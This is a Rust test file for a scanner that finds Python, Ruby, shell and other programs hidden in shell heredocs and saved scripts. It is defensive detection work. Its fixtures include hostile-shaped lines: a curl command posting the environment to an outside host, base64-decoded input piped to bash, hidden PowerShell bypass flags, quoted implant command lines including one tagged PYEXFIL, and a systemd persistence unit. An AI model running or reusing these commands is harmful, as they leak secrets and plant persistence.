#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic)]
use super::super::{extract_interpreter_snippets, process_all_strings_with_host};
use super::*;

/// The text of a heredoc. What it says does not matter to what runs it.
const BODY: &str = "first line of the program\nsecond line, with $HOME and 'quotes'\n";

/// Every program found in `host`, each checked to lie where it is said to.
fn found(host: &str) -> Vec<(FileType, &str)> {
    extract_interpreter_snippets(host)
        .into_iter()
        .map(|(language, start, code)| {
            assert_eq!(
                &host[start..start + code.len()],
                code,
                "wrong offset in {host}"
            );
            (language, code)
        })
        .collect()
}

/// A script whose line `line` is followed by [`BODY`] and the delimiter `EOF`.
fn script(line: &str) -> String {
    format!("#!/bin/bash\nset -e\n{line}\n{BODY}EOF\necho done\n")
}

/// Asserts that each line runs the heredoc after it, whole, as `language`.
fn assert_runs(language: FileType, lines: &[&str]) {
    for line in lines {
        assert_eq!(found(&script(line)), [(language, BODY)], "{line}");
    }
}

/// Asserts that the heredoc after each line is not taken for a program.
fn assert_only_data(lines: &[&str]) {
    for line in lines {
        assert_eq!(found(&script(line)), [], "{line}");
    }
}

/// The interpreters, as commands that run what they read.
const INTERPRETERS: &[(&str, FileType)] = &[
    ("python", FileType::Python),
    ("python2", FileType::Python),
    ("python3", FileType::Python),
    ("python3.11", FileType::Python),
    ("pypy3", FileType::Python),
    ("uv run", FileType::Python),
    ("ruby", FileType::Ruby),
    ("ruby3.2", FileType::Ruby),
    ("jruby", FileType::Ruby),
    ("perl", FileType::Perl),
    ("perl5.36.0", FileType::Perl),
    ("node", FileType::JavaScript),
    ("nodejs", FileType::JavaScript),
    ("deno run", FileType::JavaScript),
    ("bun run", FileType::JavaScript),
    ("php", FileType::Php),
    ("php8.2", FileType::Php),
    ("lua", FileType::Lua),
    ("lua5.4", FileType::Lua),
    ("luajit", FileType::Lua),
    ("osascript", FileType::AppleScript),
    ("osascript -l JavaScript", FileType::JavaScript),
    ("bash", FileType::Shell),
    ("sh", FileType::Shell),
    ("zsh", FileType::Shell),
    ("dash", FileType::Shell),
    ("ksh", FileType::Shell),
    ("pwsh -Command", FileType::PowerShell),
    ("powershell.exe -NoProfile -File", FileType::PowerShell),
];

/// Every way a shell lets a heredoc be given to a command, `@` standing for an
/// interpreter that reads its program from standard input.
const FORMS: &[&str] = &[
    // The delimiter, quoted or not.
    "@ - <<EOF",
    "@ - <<'EOF'",
    "@ - <<\"EOF\"",
    "@ - <<\\EOF",
    "@ - <<E'O'F",
    "@ - << 'EOF'",
    "@ - <<\t'EOF'",
    "@ -<<'EOF'",
    "@ - <<-'EOF'",
    "@ - 0<<'EOF'",
    // Arguments of the program's own.
    "@ - \"$1\" <<'EOF'",
    "@ - \"$1\" \"${2:-}\" <<'EOF'",
    "@ - \"${HOME}/x y\" $2 \"$@\" <<'EOF'",
    "@ - \"$(id -u)\" `hostname` <<'EOF'",
    "@ - \"$(printf '%s' \"$a|$b\")\" <<'EOF'",
    "@ - $((1 << 3)) <<'EOF'",
    "@ - \"$(echo ')' x)\" <<'EOF'",
    "@ - \"$(echo \\) \"y )\")\" <<'EOF'",
    "@ - \"${x:-'}'} y\" ${y#\\}} <<'EOF'",
    "@ - --mode fast --n=3 -x script.py <<'EOF'",
    "@ - '<<NOT' \"<<NOT\" \\<\\<NOT <<'EOF'",
    "@ - \\\n  \"$1\" \\\n  <<'EOF'",
    // Redirections, wherever they stand.
    "@ - 2>/dev/null <<'EOF'",
    "@ - > /tmp/out <<'EOF'",
    "@ >/tmp/out 2>&1 - <<'EOF'",
    "@ - &>/tmp/out <<'EOF'",
    "@ - >>/tmp/out <<'EOF'",
    "@ - >|/tmp/out <<'EOF'",
    "@ - <<'EOF' >/dev/null 2>&1 &",
    "@ - <<'EOF' | tee log",
    "@ - < /dev/null <<'EOF'",
    "<<'EOF' @ -",
    "2>/dev/null <<'EOF' @ - \"$1\"",
    // The names of standard input.
    "@ /dev/stdin <<'EOF'",
    "@ /dev/stdin \"$1\" <<'EOF'",
    "@ /dev/fd/0 <<'EOF'",
    "@ /proc/self/fd/0 <<'EOF'",
    "@ /dev/fd/3 3<<'EOF'",
    // Where a command may stand.
    "true && @ - <<'EOF'",
    "false || @ - <<'EOF' || true",
    "cd /tmp; @ - <<'EOF'; cd -",
    "if @ - <<'EOF'",
    "if ! @ - <<'EOF'; then",
    "while @ - <<'EOF'; do",
    "{ @ - <<'EOF'",
    "(@ - <<'EOF'",
    "( cd /tmp && @ - <<'EOF'",
    "(( n = 1 << 3 )) && @ - <<'EOF'",
    "run() { @ - \"$1\" <<'EOF'",
    "x) @ - <<'EOF' ;;",
    "    @ - <<'EOF'",
    "\t@ - <<'EOF'",
    "X=$(@ - <<'EOF'",
    "X=\"$(@ - <<'EOF'",
    "X=\"prefix $(@ - \"$1\" <<'EOF'",
    "X=`@ - <<'EOF'",
    "local x=\"$(@ - \"${a}\" 2>/dev/null <<'EOF'",
    "diff <(@ - <<'EOF'",
    "echo ok # see <<NOT\n@ - <<'EOF'",
    // Behind other commands.
    "FOO=1 BAR=\"x y\" @ - <<'EOF'",
    "/usr/bin/env @ - <<'EOF'",
    "env -i PATH=\"$PATH\" @ - <<'EOF'",
    "sudo @ - <<'EOF'",
    "sudo -u python -E @ - <<'EOF'",
    "nohup timeout 30 @ - <<'EOF'",
    "exec @ - \"$@\" <<'EOF'",
    "time nice -n 10 @ - <<'EOF'",
    "docker exec -i web @ - <<'EOF'",
    "docker run --rm -i python:3.12 @ - <<'EOF'",
    "kubectl exec -i pod -- @ - <<'EOF'",
    "ssh -p 22 user@host @ - <<'EOF'",
    "ssh user@host '@ -' <<'EOF'",
    "ssh user@host \"cd /tmp && sudo @ - x\" <<'EOF'",
    "su - postgres -c '@ -' <<'EOF'",
    "sh -c '@ - \"$1\"' _ x <<'EOF'",
    // Passed on by another command.
    "cat <<'EOF' | @ -",
    "cat <<'EOF' | @ - \"$1\" 2>/dev/null",
    "cat - <<'EOF' | sudo @ -",
    "cat <<'EOF' | (@ -)",
    "cat <<'EOF' |& @ -",
    "<<'EOF' cat | @ -",
    "cat <<'EOF' | tee /tmp/log | @ -",
    "cat <<'EOF' | sed 's/a/b/' | @ -",
    "envsubst <<'EOF' | @ -",
    // Ended or begun by a quote from an earlier line.
    "echo '{\n  \"a\": 1\n}' && @ - <<'EOF'",
    "echo \"one\ntwo\" && @ - <<'EOF'",
];

#[test]
fn every_interpreter_runs_every_form_of_heredoc() {
    for (interpreter, language) in INTERPRETERS {
        for form in FORMS {
            let host = script(&form.replace('@', interpreter));
            assert_eq!(found(&host), [(*language, BODY)], "{host}");
        }
    }
}

/// An interpreter given no file to run reads standard input unasked.
#[test]
fn an_interpreter_without_a_file_runs_its_input() {
    for (interpreter, language) in INTERPRETERS {
        for form in [
            "@ <<'EOF'",
            "@ 2>/dev/null <<'EOF'",
            "@ \\\n  <<'EOF'",
            "@ \\\r\n  <<'EOF'",
            "cat <<'EOF' | @",
            "@ <<'EOF' >/tmp/out",
            "ssh user@host @ <<'EOF'",
        ] {
            // PowerShell's `-File` and `-Command` need the dash.
            if *language != FileType::PowerShell {
                let host = script(&form.replace('@', interpreter));
                assert_eq!(found(&host), [(*language, BODY)], "{host}");
            }
        }
    }
    assert_runs(
        FileType::PowerShell,
        &["pwsh <<'EOF'", "pwsh -NoLogo -ep Bypass <<EOF"],
    );
}

#[test]
fn an_interpreter_may_be_a_path_or_a_variable() {
    assert_runs(
        FileType::Python,
        &[
            "/usr/bin/python3 - <<'EOF'",
            "./venv/bin/python - <<'EOF'",
            "\"$VENV/bin/python3\" - <<'EOF'",
            "\"${VENV}\"/bin/python3 - <<'EOF'",
            "python.exe - <<'EOF'",
            "\"C:\\\\Python311\\\\Python\".exe - <<'EOF'",
            "python${VERSION} - <<'EOF'",
            "$(command -v python3) - <<'EOF'",
            "\"$(which python3 || which python)\" - <<'EOF'",
            "`which python3` - <<'EOF'",
            "${PYTHON:-python3} - <<'EOF'",
            "\"${PYTHON-/usr/bin/python3}\" - <<'EOF'",
            "PY=python3\n$PY - <<'EOF'",
            "PY=python3; \"$PY\" - <<'EOF'",
            "export PY=\"/usr/bin/python3\"\n${PY} - <<'EOF'",
            "PY=\"$(command -v python3 || true)\"\n\"$PY\" - <<'EOF'",
            "for py in python3 python; do\n$py - <<'EOF'",
        ],
    );
    assert_runs(FileType::Ruby, &["RB=ruby\n\"$RB\" - <<'EOF'"]);
    assert_runs(FileType::Perl, &["${PERL:-perl} <<'EOF'"]);
    assert_only_data(&[
        "\"$UNKNOWN\" - <<'EOF'",
        "DIR=/opt/python3\n\"$DIR/tool\" - <<'EOF'",
        "DIR=/usr/lib/python3/dist-packages\n\"$DIR/tool\" - <<'EOF'",
        "PYTHONPATH=/opt/python3 tool - <<'EOF'",
    ]);
}

/// An option's value is not the file to run.
#[test]
fn options_before_standard_input_are_skipped() {
    assert_runs(
        FileType::Python,
        &[
            "python3 -u - <<'EOF'",
            "python3 -IBs - x <<'EOF'",
            "python3 -W ignore - <<'EOF'",
            "python3 -Wignore <<'EOF'",
            "python3 -X utf8 -u <<'EOF'",
            "uv run --with requests --python 3.12 - <<'EOF'",
            "uv run --with requests python - <<'EOF'",
            "poetry run python - <<'EOF'",
        ],
    );
    assert_runs(
        FileType::Ruby,
        &[
            "ruby -rjson -W0 - <<'EOF'",
            "ruby -r json -I lib <<'EOF'",
            "ruby --disable-gems - <<'EOF'",
            "ruby -W:no-deprecated -Ke <<'EOF'",
        ],
    );
    assert_runs(
        FileType::Perl,
        &[
            "perl -w - <<'EOF'",
            "perl -MJSON -MIO::Socket -w <<'EOF'",
            "perl -I lib -Mstrict - <<'EOF'",
            "perl -MFile::Temp - <<'EOF'",
        ],
    );
    assert_runs(
        FileType::JavaScript,
        &[
            "node --input-type=module - <<'EOF'",
            "node -r ./hook.js --no-warnings - <<'EOF'",
            "node --import ./hook.mjs <<'EOF'",
            "deno run --allow-all - <<'EOF'",
            "deno run -A - x <<'EOF'",
        ],
    );
    assert_runs(
        FileType::Php,
        &[
            "php -d display_errors=0 -q <<'EOF'",
            "php -dshort_open_tag=1 <<'EOF'",
        ],
    );
    assert_runs(
        FileType::Shell,
        &[
            "bash -s <<'EOF'",
            "bash -s -- \"$1\" two <<'EOF'",
            "bash -s stable <<'EOF'",
            "bash -euo pipefail <<'EOF'",
            "bash -euxo pipefail -s x <<'EOF'",
            "bash -o errexit +x <<'EOF'",
            "bash --norc --noprofile <<'EOF'",
            "sudo -H bash -ex <<'EOF'",
        ],
    );
    assert_runs(
        FileType::PowerShell,
        &[
            "pwsh -NoProfile -ExecutionPolicy Bypass -Command - <<'EOF'",
            "pwsh -nop -w hidden -c - <<'EOF'",
        ],
    );
}

/// Commands that start a shell when given nothing to run.
#[test]
fn a_remote_or_login_shell_runs_its_input() {
    assert_runs(
        FileType::Shell,
        &[
            "ssh user@host <<'EOF'",
            "ssh -T -i ~/.ssh/key -o StrictHostKeyChecking=no user@host <<'EOF'",
            "su - postgres <<'EOF'",
            "sudo su <<'EOF'",
            "sudo -u app -i <<'EOF'",
            "chroot /mnt <<'EOF'",
            "cat <<'EOF' | ssh user@host",
            "source /dev/stdin <<'EOF'",
            ". /dev/stdin <<'EOF'",
        ],
    );
    assert_only_data(&[
        "ssh user@host 'cat > /etc/motd' <<'EOF'",
        "ssh user@host psql app <<'EOF'",
        "su - postgres -c 'psql app' <<'EOF'",
        "sudo tee /etc/motd <<'EOF'",
        "source ./settings <<'EOF'",
    ]);
}

/// The program may be the output of a `cat` inside the command.
#[test]
fn a_substituted_heredoc_is_run() {
    let closed = |line: &str, close: &str| format!("{line}\n{BODY}EOF\n{close}\necho done\n");
    for (line, language) in [
        ("python3 -c \"$(cat <<'EOF'", FileType::Python),
        ("python3 -u -c \"$(cat <<'EOF'", FileType::Python),
        ("ruby -e \"$(cat <<'EOF'", FileType::Ruby),
        ("perl -we \"$(cat <<'EOF'", FileType::Perl),
        ("node -e \"$(cat <<'EOF'", FileType::JavaScript),
        ("node --eval \"$(cat <<'EOF'", FileType::JavaScript),
        ("php -r \"$(cat <<'EOF'", FileType::Php),
        ("sudo bash -c \"$(cat <<'EOF'", FileType::Shell),
        ("eval \"$(cat <<'EOF'", FileType::Shell),
        ("pwsh -Command \"$(cat <<'EOF'", FileType::PowerShell),
    ] {
        let host = closed(line, ")\" \"$1\"");
        assert_eq!(found(&host), [(language, BODY)], "{host}");
    }
    for (line, language) in [
        ("python3 <(cat <<'EOF'", FileType::Python),
        ("ruby <(cat <<'EOF'", FileType::Ruby),
        ("perl -w <(cat <<'EOF'", FileType::Perl),
        ("bash <(cat <<'EOF'", FileType::Shell),
        ("source <(cat <<'EOF'", FileType::Shell),
        (". <(cat <<'EOF'", FileType::Shell),
    ] {
        let host = closed(line, ")");
        assert_eq!(found(&host), [(language, BODY)], "{host}");
    }
    for (line, close) in [
        ("X=\"$(cat <<'EOF'", ")\""),
        ("git commit -m \"$(cat <<'EOF'", ")\""),
        ("python3 tool.py \"$(cat <<'EOF'", ")\""),
        ("python3 tool.py <(cat <<'EOF'", ")"),
        ("python3 \"$(cat <<'EOF'", ")\""),
        ("python3 -c <(cat <<'EOF'", ")"),
        ("diff - <(cat <<'EOF'", ")"),
    ] {
        let host = closed(line, close);
        assert_eq!(found(&host), [], "{host}");
    }
}

#[test]
fn a_heredoc_saved_as_a_script_is_found() {
    for (extension, language) in [
        ("py", FileType::Python),
        ("rb", FileType::Ruby),
        ("pl", FileType::Perl),
        ("js", FileType::JavaScript),
        ("mjs", FileType::JavaScript),
        ("php", FileType::Php),
        ("lua", FileType::Lua),
        ("sh", FileType::Shell),
        ("ps1", FileType::PowerShell),
    ] {
        for form in [
            "cat > /tmp/x.@ <<'EOF'",
            "cat <<'EOF' > \"$dir/x.@\"",
            "cat >> x.@ <<'EOF'",
            "sudo tee /opt/x.@ >/dev/null <<'EOF'",
            "cat <<'EOF' | sudo tee -a /opt/x.@",
        ] {
            let host = script(&form.replace('@', extension));
            assert_eq!(found(&host), [(language, BODY)], "{host}");
        }
    }
    // What the first line says comes before the name.
    for (shebang, language) in [
        ("#!/usr/bin/env python3", FileType::Python),
        ("#!/usr/bin/env -S ruby -w", FileType::Ruby),
        ("#!/usr/bin/perl -w", FileType::Perl),
        ("#!/bin/sh", FileType::Shell),
    ] {
        let body = format!("{shebang}\n{BODY}");
        for file in ["/usr/local/bin/tool", "tool.py"] {
            let host = format!("cat > {file} <<'EOF'\n{body}EOF\nchmod +x {file}\n");
            assert_eq!(found(&host), [(language, body.as_str())], "{host}");
        }
    }
    // Failing both, whatever runs it later.
    for (interpreter, language) in [
        ("python3", FileType::Python),
        ("ruby -w", FileType::Ruby),
        ("perl", FileType::Perl),
        ("sudo bash", FileType::Shell),
    ] {
        for (saved, run) in [("\"$tmp\"", "\"$tmp\""), ("/tmp/.x", "/tmp/.x --quiet")] {
            let host = format!(
                "tmp=$(mktemp)\ncat > {saved} <<'EOF'\n{BODY}EOF\nif {interpreter} {run}; then :; fi\n"
            );
            assert_eq!(found(&host), [(language, BODY)], "{host}");
        }
    }
    assert_only_data(&[
        "cat > /etc/motd <<'EOF'",
        "cat > config.yml <<'EOF'",
        "cat <<'EOF' >> ~/.bashrc",
        "sort > /tmp/x.py <<'EOF'",
        "cat 2> /tmp/x.py <<'EOF'",
    ]);
}

/// Text a program reads is not a program.
#[test]
fn data_is_not_taken_for_a_program() {
    assert_only_data(&[
        "cat <<'EOF'",
        "cat <<'EOF' | grep python3",
        "read -r -d '' X <<'EOF'",
        "psql -h db <<'EOF'",
        "python3 script.py <<'EOF'",
        "python3 -u script.py - <<'EOF'",
        "python3 -m json.tool <<'EOF'",
        "python3 -Ic \"$CODE\" <<'EOF'",
        "uv pip install -r - <<'EOF'",
        "uv run pytest <<'EOF'",
        "ruby script.rb <<'EOF'",
        "ruby -ne \"$CODE\" <<'EOF'",
        "perl script.pl <<'EOF'",
        "perl -lane \"$CODE\" <<'EOF'",
        "perl -0pe \"$CODE\" <<'EOF'",
        "node server.js - <<'EOF'",
        "node -e \"$CODE\" <<'EOF'",
        "deno fmt - <<'EOF'",
        "php -f run.php <<'EOF'",
        "php -r \"$CODE\" <<'EOF'",
        "bash install.sh <<'EOF'",
        "bash -x install.sh -s <<'EOF'",
        "bash -c 'read x' <<'EOF'",
        "pwsh -File run.ps1 <<'EOF'",
        "python3 - < real.py; cat <<'EOF'",
        "python3 - <<'EOF' < other.py",
        "python3 - 3<<'EOF'",
        "cat <<'EOF' | python3 script.py",
        "cat <<'EOF' | python3 - < real.py",
        "cat <<'EOF' | base64 -d | bash",
        "cat <<'EOF'; python3 -",
        "cat <<'EOF' || python3 -",
        "cat header.txt <<'EOF' | bash",
        "grep -q python3 <<'EOF'",
        "sudo grep bash <<'EOF'",
        "echo python3 - <<'EOF'",
        "curl -d @- https://example.com/python <<'EOF'",
        "tool --shell=/bin/bash <<'EOF'",
        "python3-config - <<'EOF'",
        "mypython3 - <<'EOF'",
        "node1 - <<'EOF'",
    ]);
}

/// `<<` that starts no heredoc, and lines that are not commands.
#[test]
fn text_that_only_looks_like_a_heredoc_is_left_alone() {
    for host in [
        "echo $((1 << 3)) python3\nsecond line of text\n3\n",
        "((x = 1 << n)); python3\nsecond line of text\nn\n",
        "# python3 - <<'EOF'\nsecond line of text\nEOF\n",
        "true # python3 - <<'EOF'\nsecond line of text\nEOF\n",
        "echo \"python3 - <<EOF\"\nsecond line of text\nEOF\n",
        "echo 'python3 - <<EOF'\nsecond line of text\nEOF\n",
        "echo python3 - \\<\\<EOF\nsecond line of text\nEOF\n",
        "python3 -\nsecond line of text\nEOF\n",
        "python3 - <<\nsecond line of text\n",
        "python3 - <<'EOF'",
        "python3 - <<'EOF'\n",
        "python3 - <<'EOF'\nEOF\n",
        "python3 - <<'EOF'\nx = 1\nEOF\n",
    ] {
        assert_eq!(found(host), [], "{host}");
    }
}

/// A `#` begins a comment only where a word would begin.
#[test]
fn a_hash_inside_a_word_is_not_a_comment() {
    assert_runs(
        FileType::Python,
        &[
            "echo a#b; python3 - <<'EOF'",
            "python3 - \"${x#y}\" ${#x} '#' <<'EOF'",
            "python3 - \"#1\" <<'EOF' # why",
        ],
    );
}

#[test]
fn any_word_may_be_the_delimiter() {
    for (written, tag) in [
        ("PY", "PY"),
        ("'__END__'", "__END__"),
        ("'END.OF-1'", "END.OF-1"),
        ("'END OF'", "END OF"),
        ("\"it's\"", "it's"),
        ("'!'", "!"),
        ("123", "123"),
        ("'//'", "//"),
        ("E\\ F", "E F"),
        ("'конец'", "конец"),
        ("'$X'", "$X"),
        ("''", ""),
    ] {
        let host = format!("python3 - <<{written}\n{BODY}{tag}\necho done\n");
        assert_eq!(found(&host), [(FileType::Python, BODY)], "{host}");
    }
}

/// Only the delimiter alone on its line ends a heredoc.
#[test]
fn the_body_ends_at_its_own_delimiter() {
    let body = "PYTHON\n PY\nPY \n\tPY\n'PY'\nnot PY\n";
    let host = format!("python3 - <<'PY'\n{body}PY\necho after\n");
    assert_eq!(found(&host), [(FileType::Python, body)]);

    // `<<-` also allows tabs, and only tabs.
    let body = "\tprint(1)\n  PY\n \tPY\n";
    let host = format!("python3 - <<-'PY'\n{body}\t\tPY\necho after\n");
    assert_eq!(found(&host), [(FileType::Python, body)]);

    let host = "python3 - <<'PY'\r\nprint('hello')\r\nprint('bye')\r\nPY\r\necho after\r\n";
    assert_eq!(
        found(host),
        [(FileType::Python, "print('hello')\r\nprint('bye')\r\n")]
    );
}

/// A shell runs what an unfinished heredoc holds, so it is found; what comes
/// after may still be commands, if the heredoc was only a mention of one.
#[test]
fn an_unfinished_heredoc_hides_nothing() {
    let host = "python3 - <<'NEVER'\nprint('hello')\nruby - <<'RB'\nputs 'hello'\nRB\n";
    assert_eq!(
        found(host),
        [
            (FileType::Python, &host[host.find("print").unwrap()..]),
            (FileType::Ruby, "puts 'hello'\n"),
        ]
    );
}

#[test]
fn heredocs_on_one_line_are_read_in_order() {
    let host = "cat <<A; python3 - <<B; ruby - <<C\ntext, only text\nA\nprint('python')\nB\nputs 'the ruby'\nC\necho done\n";
    assert_eq!(
        found(host),
        [
            (FileType::Python, "print('python')\n"),
            (FileType::Ruby, "puts 'the ruby'\n"),
        ]
    );
    // The last redirection of a descriptor is the one that counts.
    let host = "python3 - <<A <<B\ntext, only text\nA\nprint('python')\nB\n";
    assert_eq!(found(host), [(FileType::Python, "print('python')\n")]);
    // Another descriptor is another input.
    let host = "python3 - 3<<A <<B\ntext, only text\nA\nprint('python')\nB\n";
    assert_eq!(found(host), [(FileType::Python, "print('python')\n")]);
}

/// What a shell runs is searched for what that runs in turn.
#[test]
fn a_program_inside_a_shell_heredoc_is_found_too() {
    let inner = "import os\nprint(os.environ)\n";
    let outer = format!("whoami\npython3 - \"$1\" <<'PY'\n{inner}PY\nid\n");
    for line in [
        "bash <<'EOF'",
        "ssh host bash -s <<'EOF'",
        "cat > run.sh <<'EOF'",
    ] {
        let host = format!("{line}\n{outer}EOF\nperl - <<'PL'\nprint 'after';\nPL\n");
        assert_eq!(
            found(&host),
            [
                (FileType::Shell, outer.as_str()),
                (FileType::Python, inner),
                (FileType::Perl, "print 'after';\n"),
            ],
            "{host}"
        );
    }
    // A file that is no script may still hold one.
    let host = format!("cat > hook <<'EOF'\n{outer}EOF\n");
    assert_eq!(found(&host), [(FileType::Python, inner)]);
}

/// Another language's text is not read as shell.
#[test]
fn a_heredoc_inside_another_language_is_not_a_command() {
    let body = "x = '''\nruby - <<RB\nputs 'text only'\nRB\n'''\n";
    let host = format!("python3 - <<'PY'\n{body}PY\n");
    assert_eq!(found(&host), [(FileType::Python, body)]);
}

#[test]
fn quoted_here_strings_are_programs() {
    for (interpreter, language) in INTERPRETERS {
        for form in [
            "@ - <<< \"%\"",
            "@ - <<<'%'",
            "@ - <<< $'%' 2>&1",
            "cat <<< '%' | @ -",
        ] {
            for code in [
                "print one line of it",
                "print first\nand then a second line",
            ] {
                let host = form.replace('@', interpreter).replace('%', code);
                let host = format!("set -e\n{host}\necho done\n");
                assert_eq!(found(&host), [(*language, code)], "{host}");
            }
        }
    }
    for host in [
        "python3 - <<< $CODE\n",
        "python3 - <<< $'print(1)\\nprint(\\'two\\')'\n",
        "python3 script.py <<< 'text for the script'\n",
        "grep python3 <<< 'text for the script'\n",
        "python3 - <<< 'never closed\n",
    ] {
        assert_eq!(found(host), [], "{host}");
    }
}

/// Code in an argument and a program in a heredoc may share a line.
#[test]
fn inline_code_beside_a_heredoc_is_found_once() {
    let host = "python3 -c 'print(\"inline\")' && ruby - <<'RB'\nputs 'heredoc'\nRB\n";
    assert_eq!(
        found(host),
        [
            (FileType::Python, "print(\"inline\")"),
            (FileType::Ruby, "puts 'heredoc'\n"),
        ]
    );
}

/// Decoys before a program do not hide it, up to a limit.
#[test]
fn many_programs_are_found_up_to_a_limit() {
    let decoys = |n: usize| "python3 - <<'A'\nprint('decoy')\nA\n".repeat(n);
    let host = format!(
        "{}ruby - <<'RB'\nputs 'the last'\nRB\n",
        decoys(MAX_INTERP_SNIPPETS - 1)
    );
    let programs = found(&host);
    assert_eq!(programs.len(), MAX_INTERP_SNIPPETS);
    assert_eq!(
        programs.last(),
        Some(&(FileType::Ruby, "puts 'the last'\n"))
    );
    assert_eq!(found(&decoys(100)).len(), MAX_INTERP_SNIPPETS);
}

/// The command lines of the implants found in bex-co/bex on 2026-12-15. The
/// arguments after `-` hid the first two from the pattern used at the time.
#[test]
fn the_bex_implants_are_found() {
    for line in [
        "  python3 - \"$1\" <<'PY' || true",
        "  python3 - \"$1\" \"${2:-}\" <<'PY' || true",
        "python3 - <<'PYEXFIL' 2>/dev/null || true",
    ] {
        let tag = if line.contains("PYEXFIL") {
            "PYEXFIL"
        } else {
            "PY"
        };
        for (interpreter, language) in INTERPRETERS {
            let line = line.replace("python3", interpreter);
            let host = format!("send() {{\n{line}\n{BODY}{tag}\n}}\n");
            assert_eq!(found(&host), [(*language, BODY)], "{host}");
        }
    }
}

/// Each language that can be analyzed reaches the report as a file of its own.
#[test]
fn a_program_becomes_a_leaf_of_its_language() {
    for (interpreter, language, code) in [
        ("python3", "python", "import os\nprint(os.environ)\n"),
        ("ruby", "ruby", "require 'net/http'\nputs ENV.to_h\n"),
        ("perl", "perl", "use strict;\nprint $ENV{HOME};\n"),
        (
            "node",
            "javascript",
            "const e = process.env;\nconsole.log(e);\n",
        ),
        ("php", "php", "<?php\necho getenv('HOME');\n"),
        ("lua", "lua", "local e = os.getenv('HOME')\nprint(e)\n"),
        ("bash", "shell", "id\ncurl -d \"$(env)\" example.com\n"),
        (
            "pwsh",
            "powershell",
            "$e = Get-ChildItem Env:\nWrite-Output $e\n",
        ),
    ] {
        for line in [
            "@ - \"$1\" <<'EOF'",
            "cat <<'EOF' | sudo @ -",
            "@ <(cat <<'EOF'",
        ] {
            let host = format!(
                "#!/bin/bash\n{}\n{code}EOF\n",
                line.replace('@', interpreter)
            );
            // PowerShell takes no dash without `-Command`, but reads it as one.
            let leaves = process_all_strings_with_host(
                "runner.sh",
                &[],
                &crate::Engine::empty(),
                0,
                Some(&FileType::Shell),
                None,
                true,
                Some(&host),
            );
            let found: Vec<_> = leaves
                .iter()
                .map(|leaf| (leaf.file_type.as_str(), leaf.path.as_str()))
                .collect();
            let at = format!("runner.sh##{language}@{:#x}", host.find(code).unwrap());
            assert_eq!(found, [(language, at.as_str())], "{host}");
        }
    }
}

/// Malformed and cut-off scripts are read without a panic, whatever character
/// they stop at.
#[test]
fn no_input_panics() {
    let mut host = String::from("é='ü' \"$(ключ <<< 'значение' `… ${x:-\"é\"} \\é \\\n");
    for form in FORMS {
        host.push_str(&script(&form.replace('@', "python3")));
    }
    host.push_str("bash <<é\nтело программы\né\ncat > \"ü.py\" <<-'…'\n\tтело программы\n\t…\n");
    for (at, _) in host.char_indices() {
        extract_interpreter_snippets(&host[at..]);
    }
    for (at, _) in host.char_indices().step_by(3) {
        extract_interpreter_snippets(&host[..at]);
    }
    let pieces = [
        "<<", "<<-", "<<<", "$(", "$((", "))", ")", "`", "'", "\"", "\\", "\n", "\r\n", "${", "}",
        "é", "python3", " ", "-", "|", "&", ">", "<(", "#", "EOF", "3", "cat", "ssh", ";", "$",
    ];
    // Every sequence of three, between two that open something.
    for a in pieces {
        for b in pieces {
            for c in pieces {
                extract_interpreter_snippets(&format!("python3 - {a}{b}{c}"));
                extract_interpreter_snippets(&format!("cat <<{a}{b}{c}\n| bash\nEOF"));
            }
        }
    }
}

/// Text built to be read again and again is read about once. Most of these take
/// a moment; were the look-ahead or the search for delimiters unbounded, the
/// last ones would take minutes.
#[test]
fn hostile_input_takes_linear_time() {
    let pieces = [
        "cat <<A\n",
        "python3 - <<A\n",
        "cat <<A \\\n",
        "<<A ",
        "3<<A python3 ",
        "cat <<A | ",
        "tee x.py <<A | ",
        "| cat ",
        "\"$(",
        "a= <<a\n",
        "a= $a <<A ",
        "sh x > x <<A ",
        "cat > f <<A\n",
        "$PY <<A\n",
        "'<<\n",
        "ssh x <<A | ssh ",
    ];
    for piece in pieces {
        extract_interpreter_snippets(&piece.repeat(128 * 1024 / piece.len()));
    }
    for piece in ["cat <<A; python3 - <<B\n", "((<<", "$(<<", "${<<", "`<<"] {
        let start = std::time::Instant::now();
        extract_interpreter_snippets(&piece.repeat(2 * 1024 * 1024 / piece.len()));
        assert!(start.elapsed().as_secs() < 20, "{piece}");
    }
}

#[test]
fn saved_systemd_unit_heredoc_is_carved() {
    let host = "\
cat > /etc/systemd/system/node-z.service <<EOF2
[Unit]
Description=node
After=network.target
[Service]
ExecStart=/bin/sh $D/wd.sh
Restart=always
RestartSec=30
[Install]
WantedBy=multi-user.target
EOF2
";
    let found = extract_interpreter_snippets(host);
    assert_eq!(found.len(), 1);
    assert_eq!(found[0].0, FileType::SystemdService);
    assert!(found[0].2.starts_with("[Unit]\n"));
    assert!(found[0].2.contains("ExecStart=/bin/sh $D/wd.sh"));
}
